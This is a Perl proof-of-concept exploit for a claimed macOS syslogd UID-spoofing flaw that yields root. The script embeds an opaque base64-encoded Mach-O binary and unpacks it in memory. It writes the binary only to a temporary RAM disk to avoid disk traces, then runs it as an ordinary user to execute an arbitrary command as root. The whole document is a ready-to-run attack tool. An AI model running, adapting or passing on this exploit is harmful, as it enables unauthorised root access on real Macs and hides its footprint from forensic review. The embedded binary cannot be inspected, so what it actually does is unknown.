#!/usr/bin/perl
# CVE-2026-113929 — macOS syslogd ASL UID spoofing -> root.
#
# Self-contained Perl front-end:
#   1. the archive (poc_macho.tar.gz: universal x86_64+arm64 Mach-O, ad-hoc
#      signed, built for macOS 11+) is embedded as base64 and unpacked entirely
#      IN MEMORY (Compress::Zlib::memGunzip + tar header parse);
#   2. a RAM disk (hdiutil ram://...) is created, the binary is written to the
#      RAM disk only (no physical disk writes), executed from RAM as the current
#      unprivileged user, then the RAM disk is detached. The binary exploits
#      syslogd (forges UID 0 + ASLOption control) and runs a root command via
#      sudo -n; the default root command writes /tmp/avre-root-proof.txt.
#
# Usage (run as the normal uid, not root):
#   perl poc.pl                      # default root command
#   perl poc.pl 'id -u; whoami'      # custom root command
#
# Exit codes: 0 PWNED, 1 FAIL, 2 usage/environment.
# Tested on macOS 27.2.1 26B131 (xnu-13432.41.4~25, arm64), stock /usr/bin/perl 5.34.1.

use strict;
use warnings;
use Compress::Zlib qw(memGunzip);

my $ARCHIVE_B64 = <<'B64';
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
B64

sub b64decode {
    my ($s) = @_;
    $s =~ tr/ \t\r\n//d;
    my @a = ('A'..'Z', 'a'..'z', '0'..'9', '+', '/');
    my %m; my $i = 0;
    for my $c (@a) { $m{$c} = $i++; }
    my ($out, $buf, $bits) = ('', 0, 0);
    for my $c (split //, $s) {
        last if $c eq '=';
        next unless defined $m{$c};
        $buf = ($buf << 6) | $m{$c};
        $bits += 6;
        if ($bits >= 8) { $bits -= 8; $out .= chr(($buf >> $bits) & 0xFF); }
    }
    return $out;
}

if ($> == 0) { print "run me as a normal user (not root)\n"; exit 2; }

my $gz = b64decode($ARCHIVE_B64);
my $tar = memGunzip($gz);
die "archive unpack failed (memGunzip)\n" unless defined $tar && length($tar) >= 512;
my $tname = substr($tar, 0, 100); $tname =~ s/\0.*//s;
my $tsize_s = substr($tar, 124, 12); $tsize_s =~ s/[^0-7]//g;
my $tsize = oct($tsize_s);
my $bin = substr($tar, 512, $tsize);
die "archive: bad tar member $tname\n" unless $tsize > 0 && length($bin) == $tsize;

my ($dev, $dir, $mounted, $attached) = ('', '', 0, 0);
sub cleanup {
    system('/sbin/umount', $dir) if $mounted && $dir;
    rmdir $dir if $dir && -d $dir;
    system('/usr/bin/hdiutil', 'detach', '-quiet', $dev) if $attached && $dev;
}

my $sectors = int((length($bin) + 4096 + 511) / 512);
$sectors = 2048 if $sectors < 2048;
my $out = `/usr/bin/hdiutil attach -nobrowse -nomount ram://$sectors 2>/dev/null`;
my ($d) = ($out =~ m{(/dev/disk\d+)});
unless ($d) { print "hdiutil ram attach failed\n"; exit 2; }
$dev = $d; $attached = 1;
my $nf = `/sbin/newfs_hfs -v AVRE $dev 2>/dev/null`;
unless ($? == 0) {
    cleanup(); print "newfs_hfs failed\n"; exit 2;
}
$dir = "/tmp/avre_ram_$$";
unless (mkdir $dir) { cleanup(); print "mkdir $dir: $!\n"; exit 2; }
unless (system('/sbin/mount', '-t', 'hfs', $dev, $dir) == 0) {
    cleanup(); print "mount failed\n"; exit 2;
}
$mounted = 1;
my $path = "$dir/poc";
open(my $fh, '>', $path) or do { cleanup(); die "open $path: $!\n"; };
binmode $fh;
print $fh $bin;
close $fh;
chmod 0700, $path or do { cleanup(); die "chmod $path: $!\n"; };

my $rc = @ARGV ? system { $path } $path, $ARGV[0] : system { $path } $path;
cleanup();
if ($rc == -1) { print "exec failed: $!\n"; exit 2; }
my $sig = $rc & 127;
exit($sig ? 128 + $sig : ($rc >> 8));
